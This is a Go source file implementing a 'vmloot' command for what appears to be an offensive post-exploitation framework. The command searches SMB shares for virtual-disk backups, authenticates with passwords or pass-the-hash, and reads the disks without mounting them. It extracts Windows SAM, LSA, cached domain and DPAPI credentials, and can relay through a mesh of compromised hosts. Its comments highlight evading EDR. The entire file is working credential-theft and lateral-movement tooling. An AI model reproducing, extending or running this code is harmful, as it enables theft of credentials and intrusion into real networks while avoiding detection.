//go:build !nocap_vmloot

package command

import (
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"os"
	"path"
	"strconv"
	"strings"
	"time"

	"internal/sync-mesh/pkg/lateral"
	"internal/sync-mesh/pkg/node"
	"internal/sync-mesh/pkg/vmloot"
)

// VmlootCommand loots Windows credentials from virtual-disk backups (VHD/VHDX/
// VMDK) found on SMB shares or local paths — WITHOUT mounting them. It reads the
// container surgically (random-access, no qemu-nbd, no root, no full-disk copy),
// parses the guest NTFS + registry hives, and recovers SAM/LSA/DCC2 + DPAPI
// entirely OFFLINE, never touching the live guest OS or its EDR. It runs over the
// mesh (--via) and supports pass-the-hash (Go SMB2, unlike qemu-nbd tooling).
//
// This fuses three public tools: no-mount random-access reads (VmdkReader), the
// share-discovery/automation layer (VHDVomit), and offline SAM/LSA/DCC2/DPAPI
// extraction (VMkatz).
//
// Rest-gaps (honest): NTDS.dit (ESE) and memory snapshots are NOT parsed — use
// `extract` then process offline. Compressed VMDK / delta chains / dirty VHDX
// logs / NTFS-compressed data / BitLocker are not handled. See vmloot.RestGaps.
type VmlootCommand struct {
	node *node.Node // may be nil; only required for --via
}

func NewVmlootCommand(n *node.Node) *VmlootCommand { return &VmlootCommand{node: n} }

func (c *VmlootCommand) Name() string { return "vmloot" }

func (c *VmlootCommand) Description() string {
	return "offline virtual-disk credential looting (find|ls|extract|secrets; VHD/VHDX/VMDK no-mount, SAM/LSA/DCC2/DPAPI; PtH + --via)"
}

const vmlootUsage = "usage: vmloot <find|ls|extract|secrets> ...\n" +
	"  find <host> [--user U --secret S --domain D --port N] [--share S] [--pattern GLOB] [--depth N] [--max N] [--via P]\n" +
	"  ls <disk> [guestpath] [--user U --secret S] [--via P]\n" +
	"  extract <disk> <guestpath> [--out FILE] [--max BYTES] [--user U --secret S] [--via P]\n" +
	"  secrets <disk> [--user U --secret S] [--via P] [--no-redact]\n" +
	"  <disk> = a local path (on the rascal), or smb://HOST[:PORT]/SHARE/path/to/disk.vhdx\n" +
	"  secret = plaintext | 32-hex NT hash (pass-the-hash) | LM:NT | '-' (null session)"

// Execute dispatches the sub-command.
func (c *VmlootCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	toks := strings.Fields(rawArgs)
	if len(toks) == 0 {
		return "", fmt.Errorf(vmlootUsage)
	}
	sub := strings.ToLower(toks[0])
	rest := toks[1:]

	ctx, cancel := context.WithTimeout(ctx, 5*time.Minute)
	defer cancel()

	switch sub {
	case "find":
		return c.doFind(ctx, rest)
	case "ls":
		return c.doLs(ctx, rest)
	case "extract":
		return c.doExtract(ctx, rest)
	case "secrets":
		return c.doSecrets(ctx, rest)
	default:
		return "", fmt.Errorf("unknown vmloot sub-command %q\n%s", sub, vmlootUsage)
	}
}

// vmlootFlags holds parsed common flags.
type vmlootFlags struct {
	user, secret, domain string
	port                 int
	share, pattern       string
	depth, max           int
	out                  string
	via                  string
	noRedact             bool
}

// parseFlags reads --flags from toks and returns the leading positional args.
func parseFlags(toks []string) ([]string, vmlootFlags, error) {
	f := vmlootFlags{port: 445, depth: 5, max: 500}
	var pos []string
	for i := 0; i < len(toks); i++ {
		t := toks[i]
		if !strings.HasPrefix(t, "--") {
			pos = append(pos, t)
			continue
		}
		if t == "--no-redact" {
			f.noRedact = true
			continue
		}
		if i+1 >= len(toks) {
			return nil, f, fmt.Errorf("%s needs a value", t)
		}
		i++
		v := toks[i]
		var err error
		switch t {
		case "--user":
			f.user = v
		case "--secret":
			f.secret = v
		case "--domain":
			f.domain = v
		case "--port":
			if f.port, err = strconv.Atoi(v); err != nil {
				return nil, f, fmt.Errorf("invalid --port %q", v)
			}
		case "--share":
			f.share = v
		case "--pattern":
			f.pattern = v
		case "--depth":
			if f.depth, err = strconv.Atoi(v); err != nil {
				return nil, f, fmt.Errorf("invalid --depth %q", v)
			}
		case "--max":
			if f.max, err = strconv.Atoi(v); err != nil {
				return nil, f, fmt.Errorf("invalid --max %q", v)
			}
		case "--out":
			f.out = v
		case "--via":
			f.via = v
		default:
			return nil, f, fmt.Errorf("unknown flag %q", t)
		}
	}
	return pos, f, nil
}

func (c *VmlootCommand) creds(f vmlootFlags) (lateral.SMBCreds, error) {
	hops, err := parseVia(c.node, f.via)
	if err != nil {
		return lateral.SMBCreds{}, err
	}
	pass, hash := lateral.ParseSMBSecret(f.secret)
	return lateral.SMBCreds{
		User: f.user, Password: pass, Hash: hash, Domain: f.domain,
		Dialer: smbDialerFor(c.node, hops),
	}, nil
}

// --- find ---------------------------------------------------------------------

func (c *VmlootCommand) doFind(ctx context.Context, toks []string) (string, error) {
	pos, f, err := parseFlags(toks)
	if err != nil {
		return "", err
	}
	if len(pos) < 1 {
		return "", fmt.Errorf("find needs <host>\n%s", vmlootUsage)
	}
	creds, err := c.creds(f)
	if err != nil {
		return "", err
	}
	pattern := f.pattern
	if pattern == "" {
		pattern = "*.vhd,*.vhdx,*.avhdx,*.vmdk"
	}

	var shares []string
	if f.share != "" {
		shares = []string{f.share}
	}
	var all []lateral.ShareEntry
	for _, pat := range strings.Split(pattern, ",") {
		entries, err := lateral.SMBSearch(ctx, pos[0], f.port, creds, lateral.SearchOptions{
			Shares: shares, Pattern: strings.TrimSpace(pat), MaxDepth: f.depth, MaxHits: f.max,
		})
		if err != nil {
			return "", err
		}
		all = append(all, entries...)
	}
	out := struct {
		Host    string               `json:"host"`
		Action  string               `json:"action"`
		Entries []lateral.ShareEntry `json:"entries"`
	}{Host: pos[0], Action: "find", Entries: all}
	b, _ := json.Marshal(out)
	return string(b), nil
}

// --- disk source abstraction --------------------------------------------------

// openDiskSource resolves a <disk> argument to an io.ReaderAt over the raw
// container bytes, its size, a display name, and a closer.
func (c *VmlootCommand) openDiskSource(ctx context.Context, disk string, f vmlootFlags) (io.ReaderAt, int64, string, func(), error) {
	if strings.HasPrefix(strings.ToLower(disk), "smb://") {
		host, port, share, filePath, err := parseSMBURL(disk, f.port)
		if err != nil {
			return nil, 0, "", nil, err
		}
		creds, err := c.creds(f)
		if err != nil {
			return nil, 0, "", nil, err
		}
		ra, size, closer, err := lateral.SMBOpenReaderAt(ctx, host, port, creds, share, filePath)
		if err != nil {
			return nil, 0, "", nil, err
		}
		return ra, size, path.Base(filePath), closer, nil
	}
	// Local path on the rascal host.
	fh, err := os.Open(disk)
	if err != nil {
		return nil, 0, "", nil, err
	}
	fi, err := fh.Stat()
	if err != nil {
		fh.Close()
		return nil, 0, "", nil, err
	}
	return fh, fi.Size(), path.Base(disk), func() { fh.Close() }, nil
}

// parseSMBURL splits smb://host[:port]/share/path/to/file.
func parseSMBURL(u string, defaultPort int) (host string, port int, share, filePath string, err error) {
	rest := u[len("smb://"):]
	slash := strings.IndexByte(rest, '/')
	if slash < 0 {
		return "", 0, "", "", fmt.Errorf("smb URL needs /share/path: %q", u)
	}
	hostPart := rest[:slash]
	tail := rest[slash+1:]
	port = defaultPort
	if h, p, ok := strings.Cut(hostPart, ":"); ok {
		host = h
		if port, err = strconv.Atoi(p); err != nil {
			return "", 0, "", "", fmt.Errorf("invalid port in %q", u)
		}
	} else {
		host = hostPart
	}
	sh, fp, ok := strings.Cut(tail, "/")
	if !ok || fp == "" {
		return "", 0, "", "", fmt.Errorf("smb URL needs /share/path: %q", u)
	}
	return host, port, sh, fp, nil
}

// --- ls -----------------------------------------------------------------------

func (c *VmlootCommand) doLs(ctx context.Context, toks []string) (string, error) {
	pos, f, err := parseFlags(toks)
	if err != nil {
		return "", err
	}
	if len(pos) < 1 {
		return "", fmt.Errorf("ls needs <disk> [guestpath]\n%s", vmlootUsage)
	}
	guestPath := `\`
	if len(pos) >= 2 {
		guestPath = pos[1]
	}
	ra, size, name, closer, err := c.openDiskSource(ctx, pos[0], f)
	if err != nil {
		return "", err
	}
	defer closer()

	vol, disk, err := vmloot.OpenVolume(ra, size, name)
	if err != nil {
		return "", err
	}
	entries, err := vol.ListDir(guestPath)
	if err != nil {
		return "", err
	}
	out := struct {
		Disk     string        `json:"disk"`
		Format   string        `json:"format"`
		Path     string        `json:"path"`
		Entries  []dirEntryOut `json:"entries"`
		Warnings []string      `json:"warnings,omitempty"`
	}{Disk: name, Format: disk.Format(), Path: guestPath, Warnings: disk.Warnings()}
	for _, e := range entries {
		out.Entries = append(out.Entries, dirEntryOut{Name: e.Name, Dir: e.IsDir, Size: e.Size})
	}
	b, _ := json.Marshal(out)
	return string(b), nil
}

type dirEntryOut struct {
	Name string `json:"name"`
	Dir  bool   `json:"dir"`
	Size int64  `json:"size"`
}

// --- extract ------------------------------------------------------------------

func (c *VmlootCommand) doExtract(ctx context.Context, toks []string) (string, error) {
	pos, f, err := parseFlags(toks)
	if err != nil {
		return "", err
	}
	if len(pos) < 2 {
		return "", fmt.Errorf("extract needs <disk> <guestpath>\n%s", vmlootUsage)
	}
	ra, size, name, closer, err := c.openDiskSource(ctx, pos[0], f)
	if err != nil {
		return "", err
	}
	defer closer()

	vol, _, err := vmloot.OpenVolume(ra, size, name)
	if err != nil {
		return "", err
	}
	file, err := vol.OpenFile(pos[1])
	if err != nil {
		return "", err
	}
	fsize := file.Size()

	// Cap the in-band (base64) return; larger files must go to --out on the rascal.
	cap64 := int64(f.max)
	if cap64 <= 0 || f.max == 500 { // default sentinel → use a byte cap for extract
		cap64 = 25 << 20
	}

	h := sha256.New()
	if f.out != "" {
		w, err := os.Create(f.out)
		if err != nil {
			return "", err
		}
		defer w.Close()
		n, err := io.Copy(io.MultiWriter(w, h), io.NewSectionReader(file, 0, fsize))
		if err != nil {
			return "", err
		}
		out := struct {
			Guestpath string `json:"guestpath"`
			Out       string `json:"out"`
			Size      int64  `json:"size"`
			SHA256    string `json:"sha256"`
		}{pos[1], f.out, n, hex.EncodeToString(h.Sum(nil))}
		b, _ := json.Marshal(out)
		return string(b), nil
	}

	if fsize > cap64 {
		return "", fmt.Errorf("%s is %d bytes (> %d cap); re-run with --out <rascal-path> then `download`, or raise --max", pos[1], fsize, cap64)
	}
	buf := make([]byte, fsize)
	if _, err := file.ReadAt(buf, 0); err != nil && err != io.EOF {
		return "", err
	}
	h.Write(buf)
	out := struct {
		Guestpath string `json:"guestpath"`
		Size      int64  `json:"size"`
		SHA256    string `json:"sha256"`
		Data      string `json:"data"` // base64
	}{pos[1], fsize, hex.EncodeToString(h.Sum(nil)), base64.StdEncoding.EncodeToString(buf)}
	b, _ := json.Marshal(out)
	return string(b), nil
}

// --- secrets ------------------------------------------------------------------

func (c *VmlootCommand) doSecrets(ctx context.Context, toks []string) (string, error) {
	pos, f, err := parseFlags(toks)
	if err != nil {
		return "", err
	}
	if len(pos) < 1 {
		return "", fmt.Errorf("secrets needs <disk>\n%s", vmlootUsage)
	}
	ra, size, name, closer, err := c.openDiskSource(ctx, pos[0], f)
	if err != nil {
		return "", err
	}
	defer closer()

	vol, disk, err := vmloot.OpenVolume(ra, size, name)
	if err != nil {
		return "", err
	}
	res, err := vmloot.Loot(vol, disk, !f.noRedact)
	if err != nil {
		return "", err
	}
	b, _ := json.Marshal(res)
	return string(b), nil
}
